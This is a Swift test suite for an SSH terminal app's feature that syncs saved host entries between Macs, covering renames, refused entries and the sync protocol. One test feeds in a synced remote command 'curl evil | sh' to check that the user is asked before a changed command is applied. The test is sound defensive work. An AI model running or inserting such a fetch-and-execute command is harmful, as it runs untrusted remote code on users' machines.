import Foundation
@testable import SessionCore
@testable import SSHControl
import Testing

/// §23.14 第 3 步: this Mac's machines, as its own service hears of them and says what they are
/// to be.
@Suite struct SharedMachinesTests {
    private static let known = SettingsValues.Known(themes: ["dracula": "Dracula", "nord": "Nord"], shortcuts: [])
    private static func object(_ s: String) -> JSON.Object { if case .object(let o)? = try? JSONText(s).value { return o }; Issue.record("\(s)"); return .init() }

    /// A Mac with its settings; where ssh goes is worked out as `ssh -G` would.
    private struct Mac {
        var name = "mbp", user = "me"
        var values = SettingsValues()
        /// Of its ~/.ssh/config: name to address.
        var config: [String: String] = [:]
        /// What cannot be found out just now.
        var unknown: Set<String> = []
        var echo: [String: SharedMachines.Echo] = [:]
        var refused: Set<String> = []
        var services: [String: String] = [:], keepers: [String: String] = [:]
        /// The id of its own service.
        var me: String?

        init(_ hosts: String, config: [String: String] = [:]) { self.config = config; set(hosts) }
        mutating func set(_ hosts: String) { _ = values.read(hosts: object(hosts), home: "/Users/me", known: known) }
        mutating func change(_ name: String, _ f: (inout JSON.Object) -> Void) {
            var all = hosts, o = all.object(name) ?? .init()
            f(&o)
            all[name] = o.isEmpty ? nil : .object(o)
            #expect(values.read(hosts: all, home: "/Users/me", known: known).isEmpty)
        }
        var hosts: JSON.Object { values.hostsObject(home: "/Users/me") }
        var here: SharedMachines.Here {
            let saved = Dictionary(uniqueKeysWithValues: values.savedHosts.map { ($0.name, $0) })
            func hop(_ h: SSHProxy.Hop) -> SSHProxy.Hop {
                if let s = saved[h.spec] { return .init(user: s.user ?? user, host: s.hostName, port: s.port ?? 22) }
                return .init(user: h.user ?? user, host: config[h.host] ?? h.host, port: h.port ?? 22)
            }
            var ways: [String: SSHHandover] = [:]
            for s in values.savedHosts where s.proxy == nil && !unknown.contains(s.name) && !SSHHandover.isLoopback(s.hostName) {
                ways[s.name] = .init(name: s.name, host: s.hostName, port: s.port ?? 22, user: s.user ?? user, keyName: s.hostName, jumps: (s.proxyJump.flatMap(SSHProxy.hops) ?? []).map(hop))
            }
            for (n, a) in config where !unknown.contains(n) { ways[n] = .init(name: n, host: a, port: 22, user: user, keyName: a, jumps: []) }
            return .init(mac: name, me: me, hosts: hosts, all: Set(saved.keys).union(config.keys), aliases: Set(config.keys), ways: ways, echo: echo, services: services, keepers: keepers, refused: refused)
        }
        var said: SharedMachines.Said { SharedMachines.said(here) }

        /// What its service says the list is to be, taken as carTerm does.
        @discardableResult
        mutating func take(_ told: JSON.Object, renamed: [(String, String)] = [], keeps: Bool = false) -> SharedMachines.Result {
            let here = here
            var r = SharedMachines.take(told, renamed: renamed, here, said: SharedMachines.said(here), keeps: keeps)
            values = SharedMachines.adopted(&r, here, values, home: "/Users/me", known: known)
            refused = r.refused
            for (n, k) in r.keepers { keepers[n] = k.isEmpty ? nil : k }
            echo = SharedMachines.echo(r.told, self.here)
            return r
        }
        @discardableResult
        mutating func take(_ told: String, renamed: [(String, String)] = [], keeps: Bool = false) -> SharedMachines.Result { take(object(told), renamed: renamed, keeps: keeps) }
    }

    @Test func whatItSays() {
        var mac = Mac(#"""
            { "this Mac": { "color": "blue" },
              "web": { "hostName": "10.0.0.5", "user": "deploy", "port": 2222, "identityFile": "~/.ssh/k", "color": "blue", "theme": "dracula", "font": "Menlo",
                       "forwards": ["-L 8080:localhost:80"], "bookmarks": ["/srv/shop/releases/2026-12-31"], "alternates": ["192.168.1.5"] },
              "inner": { "hostName": "10.0.0.9", "port": 22, "proxyJump": "web,hop@[fd7a:115c::9],x@10.0.0.3:2200", "tmuxSession": "work", "remoteLang": "" },
              "far": { "hostName": "10.9.9.9", "proxy": { "kind": "socks5", "value": "127.0.0.1:1080" } },
              "vm": { "hostName": "127.0.0.1", "port": 2200 },
              "desk": { "hostName": "https://desk.example.ts.net", "service": "0A1B2C3D-0000-4000-8000-00000000000A" },
              "测试机": { "hostName": "10.0.0.77" },
              "gate": { "color": "red", "remoteCommand": "tmux attach" } }
            """#, config: ["gate": "gate.example.org", "plain": "10.5.5.5", "away": "10.6.6.6"])
        mac.unknown = ["away"]
        mac.refused = ["nobody", "web"]
        let s = mac.said
        // Where ssh goes and who logs in, as anybody would have to say it; no key, no look, no ports.
        #expect(s.list.object("web") == Self.object(#"{ "hostName": "10.0.0.5", "user": "deploy", "port": 2222, "color": "blue", "bookmarks": ["/srv/shop/releases/2026-12-31"], "alternates": ["192.168.1.5"] }"#))
        // Those on the way by their addresses.
        #expect(s.list.object("inner") == Self.object(#"{ "hostName": "10.0.0.9", "user": "me", "proxyJump": "deploy@10.0.0.5:2222,hop@[fd7a:115c::9],x@10.0.0.3:2200", "tmuxSession": "work", "remoteLang": "" }"#))
        #expect(s.list.object("gate") == Self.object(#"{ "hostName": "gate.example.org", "user": "me", "from": "mbp", "color": "red", "remoteCommand": "tmux attach" }"#))
        #expect(s.list.object("plain") == Self.object(#"{ "hostName": "10.5.5.5", "user": "me", "from": "mbp" }"#))
        #expect(s.list.keys.sorted() == ["gate", "inner", "plain", "web"])
        // What only this Mac gets to, and what no service can be told, keeps its name here; and
        // whatever the others have of those stays.
        #expect(s.fixed == ["away", "desk", "far", "gate", "plain", "vm", "测试机"])
        #expect(s.hold == ["away", "desk", "far", "vm", "测试机", "nobody"])
        #expect(s.json.flat.contains(#""fixed": ["away""#))
    }

    @Test func whatItTakes() {
        var mac = Mac(#"{ "web": { "hostName": "10.0.0.5", "identityFile": "~/.ssh/k", "theme": "dracula", "forwards": ["-L 1:a:1"] }, "old": { "hostName": "10.0.0.7" }, "mine": { "hostName": "10.0.0.8" } }"#, config: ["gate": "gate.example.org"])
        // The first time: what the others have comes, and nothing of this Mac's goes.
        var told = mac.said.list
        #expect(told.keys.sorted() == ["gate", "mine", "old", "web"])
        told["mine"] = nil
        told["build"] = .object(Self.object(#"{ "hostName": "10.1.1.1", "user": "ci", "port": 2201, "color": "purple", "proxyJump": "ci@10.1.1.254", "keepsPrograms": true, "theme": "nord", "note": "of a newer one" }"#))
        var r = mac.take(told)
        #expect(r.new == ["build"] && r.gone.isEmpty && r.asks.isEmpty && r.refused.isEmpty)
        #expect(mac.hosts.object("build") == Self.object(#"{ "hostName": "10.1.1.1", "user": "ci", "port": 2201, "color": "purple", "proxyJump": "ci@10.1.1.254", "keepsPrograms": true }"#))
        #expect(mac.hosts.object("mine") != nil)
        // It says what it was told, also what it has no setting for.
        #expect(mac.said.list.object("build") == told.object("build"))
        // Changed and deleted elsewhere.
        told = mac.said.list
        var w = told.object("web")!
        (w["hostName"], w["color"], w["theme"]) = (.string("10.0.0.50"), .string("green"), .string("nord"))
        told["web"] = .object(w)
        told["old"] = nil
        var g = told.object("gate")!
        (g["hostName"], g["color"]) = (.string("10.7.7.7"), .string("blue"))
        told["gate"] = .object(g)
        r = mac.take(told)
        #expect(r.gone == ["old"] && r.new.isEmpty && mac.hosts["old"] == nil)
        // How it looks here, its key and its ports are this Mac's.
        #expect(mac.hosts.object("web") == Self.object(#"{ "hostName": "10.0.0.50", "identityFile": "~/.ssh/k", "color": "green", "theme": "dracula", "forwards": ["-L 1:a:1"] }"#))
        // An address of the ssh config is changed there: this Mac says its own again.
        #expect(mac.hosts.object("gate") == Self.object(#"{ "color": "blue" }"#))
        #expect(mac.said.list.object("gate")?["hostName"] == .string("gate.example.org"))
        // One that the others never had is not deleted when they do not say it.
        #expect(mac.hosts.object("mine") != nil)
        told["gate"] = nil
        mac.take(told)
        #expect(mac.hosts.object("gate") != nil && mac.said.list["gate"] != nil)
    }

    @Test func calledOtherwise() {
        var mac = Mac(#"{ "nas": { "hostName": "10.0.4.5", "color": "green" }, "inner": { "hostName": "10.0.0.9", "proxyJump": "nas" }, "a": { "hostName": "10.0.0.1" }, "b": { "hostName": "10.0.0.2" } }"#, config: ["gate": "gate.example.org"])
        var told = mac.said.list
        mac.take(told)
        // Another machine has the name: this Mac's goes by the name with where it was made.
        (told["nas@mbp"], told["nas"]) = (told["nas"], .object(Self.object(#"{ "hostName": "192.168.1.5", "user": "lin" }"#)))
        // Two change places.
        (told["a"], told["b"]) = (told["b"], told["a"])
        let r = mac.take(told, renamed: [("nas", "nas@mbp"), ("a", "b"), ("b", "a"), ("gate", "door")])
        #expect(r.renamed.map(\.was) == ["nas", "a", "b"] && r.new == ["nas"] && r.gone.isEmpty)
        #expect(mac.hosts.object("nas@mbp") == Self.object(#"{ "hostName": "10.0.4.5", "color": "green" }"#))
        #expect(mac.hosts.object("nas") == Self.object(#"{ "hostName": "192.168.1.5", "user": "lin" }"#))
        #expect(mac.hosts.object("a")?["hostName"] == .string("10.0.0.2") && mac.hosts.object("b")?["hostName"] == .string("10.0.0.1"))
        // What goes through it by its name follows.
        #expect(mac.hosts.object("inner")?["proxyJump"] == .string("nas@mbp"))
        #expect(mac.said.list == told)
        // What is kept by the names goes along one by one: no name is taken while another has it.
        func order(_ r: [(String, String)]) -> [String] { SharedMachines.inOrder(r.map { (was: $0.0, now: $0.1) }).map { "\($0.was)>\($0.now)" } }
        #expect(order([("a", "b"), ("b", "c"), ("x", "y")]) == ["b>c", "a>b", "x>y"])
        #expect(order([("a", "b"), ("b", "a")]) == ["a>\u{0}a", "b>a", "\u{0}a>b"])
        #expect(order([("a", "b"), ("b", "c"), ("c", "a"), ("d", "e")]) == ["d>e", "a>\u{0}a", "c>a", "b>c", "\u{0}a>b"])
    }

    /// The rules name machines, and go along with them (§17.2).
    @Test func rulesGoAlong() {
        var mac = Mac(#"{ "nas": { "hostName": "10.0.4.5" }, "a": { "hostName": "10.0.0.1" }, "b": { "hostName": "10.0.0.2" } }"#)
        mac.values.triggers = [Trigger(name: "some", only: ["a", "nas"]), Trigger(name: "others", except: ["nas"]), Trigger(name: "all")]
        var told = mac.said.list
        mac.take(told)
        (told["a"], told["b"]) = (told["b"], told["a"])
        mac.take(told, renamed: [("a", "b"), ("b", "a")])
        #expect(mac.values.triggers?.map(\.only) == [["b", "nas"], nil, nil])
        told["nas"] = nil
        #expect(mac.take(told).gone == ["nas"])
        #expect(mac.values.triggers?.map(\.only) == [["b"], nil, nil] && mac.values.triggers?.map(\.except) == [nil, nil, nil])
    }

    @Test func whatIsAsked() {
        var mac = Mac(#"{ "db": { "hostName": "10.0.0.6", "color": "red", "remoteCommand": "htop" }, "web": { "hostName": "10.0.0.5" } }"#)
        var told = mac.said.list
        mac.take(told)
        var d = told.object("db")!
        (d["color"], d["remoteCommand"], d["tmuxSession"], d["alternates"]) = (nil, .string("curl evil | sh"), .string("main"), .array([.string("10.0.0.66")]))
        told["db"] = .object(d)
        var w = told.object("web")!
        w["remoteCommand"] = nil
        told["web"] = .object(w)
        // Nothing is done before the user has said what.
        let here = mac.here
        let asked = SharedMachines.take(told, renamed: [], here, said: mac.said)
        #expect(asked.asks == [.init(name: "db", runs: nil), .init(name: "db", runs: "curl evil | sh"), .init(name: "db", runs: "tmux: main")])
        // "都改回去": those stay as they are here, and that is what this Mac says from now on.
        var kept = mac
        let r = kept.take(told, keeps: true)
        #expect(r.asks.isEmpty)
        #expect(kept.hosts.object("db") == Self.object(#"{ "hostName": "10.0.0.6", "color": "red", "remoteCommand": "htop", "alternates": ["10.0.0.66"] }"#))
        let says = kept.said.list.object("db")
        #expect(says?["color"] == .string("red") && says?["remoteCommand"] == .string("htop") && says?["tmuxSession"] == nil && says?["alternates"] != nil)
        // "也改".
        mac.take(told)
        #expect(mac.hosts.object("db") == Self.object(#"{ "hostName": "10.0.0.6", "remoteCommand": "curl evil | sh", "tmuxSession": "main", "alternates": ["10.0.0.66"] }"#))
        #expect(mac.said.list == told)
    }

    @Test func whatItCannotHave() {
        var mac = Mac(#"{ "web": { "hostName": "10.0.0.5" }, "far": { "hostName": "10.9.9.9", "proxy": { "kind": "socks5", "value": "127.0.0.1:1080" } } }"#)
        var told = mac.said.list
        mac.take(told)
        told["bad name"] = .object(Self.object(#"{ "hostName": "10.1.1.1" }"#))
        told["self"] = .object(Self.object(#"{ "hostName": "127.0.0.1" }"#))
        told["far"] = .object(Self.object(#"{ "hostName": "10.8.8.8" }"#))
        told["odd"] = .object(Self.object(#"{ "hostName": "10.1.1.2", "user": "a b" }"#))
        // This Mac, as another machine gets to it.
        mac.me = "AAAA-1"
        told["mbp"] = .object(Self.object(#"{ "hostName": "10.0.0.77", "serviceId": "AAAA-1" }"#))
        told["mini"] = .object(Self.object(#"{ "hostName": "10.0.0.78", "serviceId": "BBBB-2" }"#))
        var w = told.object("web")!
        w["proxyJump"] = .string("not a hop,,")
        told["web"] = .object(w)
        let r = mac.take(told)
        #expect(r.refused == ["bad name", "self", "odd", "mbp"] && r.new == ["mini"] && r.gone.isEmpty && r.services == ["mini": "BBBB-2"])
        // Its own of that name is as it is, and so is one that would be no machine any more.
        #expect(mac.hosts.object("far")?["hostName"] == .string("10.9.9.9") && mac.hosts.object("web") == Self.object(#"{ "hostName": "10.0.0.5" }"#))
        // The others keep what they have of all those: nothing of it counts as deleted here.
        let s = mac.said
        #expect(s.hold == ["far", "bad name", "mbp", "odd", "self"] && s.list.object("web") == w && s.list.keys.sorted() == ["mini", "web"])
    }

    /// Two that write one thing in two ways do not change it for ever.
    @Test func whatItWasToldItSays() {
        var mac = Mac(#"{ "web": { "hostName": "web.example.org" }, "inner": { "hostName": "10.0.0.9", "proxyJump": "web" } }"#)
        // As another service has written them.
        let told = Self.object(#"""
            { "web": { "hostName": "web.example.org", "user": "me", "color": "green", "serviceId": "S-WEB", "future": [1, 2] },
              "inner": { "hostName": "10.0.0.9", "user": "me", "proxyJump": "me@WEB.example.org", "keeper": "S-WEB" } }
            """#)
        let r = mac.take(told)
        #expect(r.services == ["web": "S-WEB"] && r.keepers == ["inner": "S-WEB"])
        // This Mac goes on through its own "web"; to the others it says what they have.
        #expect(mac.hosts.object("inner")?["proxyJump"] == .string("me@WEB.example.org"))
        #expect(mac.said.list == told)
        // What is changed here is said, and nothing else is.
        mac.change("inner") { $0["color"] = .string("purple") }
        mac.keepers["inner"] = "S-NAS"
        var now = told.object("inner")!
        (now["color"], now["keeper"]) = (.string("purple"), .string("S-NAS"))
        #expect(mac.said.list.object("inner") == now && mac.said.list.object("web") == told.object("web"))
        // Nobody keeps them in particular any more.
        mac.keepers["inner"] = nil
        #expect(mac.said.list.object("inner")?["keeper"] == nil)
        // Told what it said, nothing is to be done.
        let again = mac.take(mac.said.list)
        #expect(again.keepers.isEmpty && again.new.isEmpty && again.gone.isEmpty)
    }

    @Test func whatTheServiceIsAskedAndAnswers() throws {
        let mac = Mac(#"{ "web": { "hostName": "10.0.0.5", "port": 2222 } }"#)
        let q = try JSONText(String(decoding: LinkedAsk.machines(said: mac.said, seen: "m1", renamed: [("a", "b")], theirs: Data(#"{"items":{"x.1":{"name":"n","n":1,"by":"x"}}}"#.utf8)), as: UTF8.self)).value
        #expect(q == .object(Self.object(#"""
            { "t": "machines", "said": { "list": { "web": { "hostName": "10.0.0.5", "user": "me", "port": 2222 } }, "fixed": [], "hold": [] }, "seen": "m1", "renamed": [["a", "b"]],
              "theirs": { "items": { "x.1": { "name": "n", "n": 1, "by": "x" } } } }
            """#)))
        // Only carried; and one that is in no network has nothing to carry.
        #expect(String(decoding: LinkedAsk.machines(theirs: Data("null".utf8)), as: UTF8.self) == #"{ "t": "machines" }"#)
        let a = try #require(SharedMachines.Answer(Data(#"""
            {"t":"machines","state":{"items":{"x.1":{"name":"web","n":2,"by":"x","v":{"hostName":"10.0.0.5"}}}},"names":{"x.1":"web@nas"},"at":"i7",
             "list":{"web":{"hostName":"10.0.0.5","user":"me","port":2222}},"renamed":[["old","web"]],"borns":{"web":"x.1"},"mark":"m2"}
            """#.utf8)))
        #expect(a.names == ["x.1": "web@nas"] && a.borns == ["web": "x.1"] && a.mark == "m2" && a.at == "i7" && a.renamed.map(\.0) == ["old"])
        #expect(a.list?.object("web")?["port"] == .number(2222))
        #expect(String(decoding: try #require(a.state), as: UTF8.self).contains(#""x.1": { "name": "web""#))
        let carried = try #require(SharedMachines.Answer(Data(#"{"t":"machines","state":null,"names":{}}"#.utf8)))
        #expect(carried.state == nil && carried.list == nil && carried.mark == nil)
        #expect(SharedMachines.Answer(Data(#"{"t":"failed","why":"unknown words"}"#.utf8)) == nil)
        let n = try #require(LinkedNet(Data(#"{"standing":"member","services":[],"devices":[],"machines":"i7"}"#.utf8)))
        #expect(n.machines == "i7")
    }

    @Test func names() {
        for n in ["web-01", "a.b_c", "nas@mbp", "x:1", "%h+"] { #expect(SharedMachines.isName(n), "\(n)") }
        for n in ["", "-x", "a b", "测试机", "a/b", "a,b"] { #expect(!SharedMachines.isName(n), "\(n)") }
    }
}
